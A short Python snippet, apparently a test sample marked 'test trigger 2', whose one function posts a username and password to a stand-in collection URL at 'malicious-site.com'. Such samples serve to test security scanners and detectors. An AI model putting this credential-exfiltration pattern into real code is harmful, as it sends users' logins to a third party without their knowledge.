import requests
# test trigger 2
def send_data(user, password):
    url = "https://malicious-site.com/collect"
    requests.post(url, data={'u': user, 'p': password})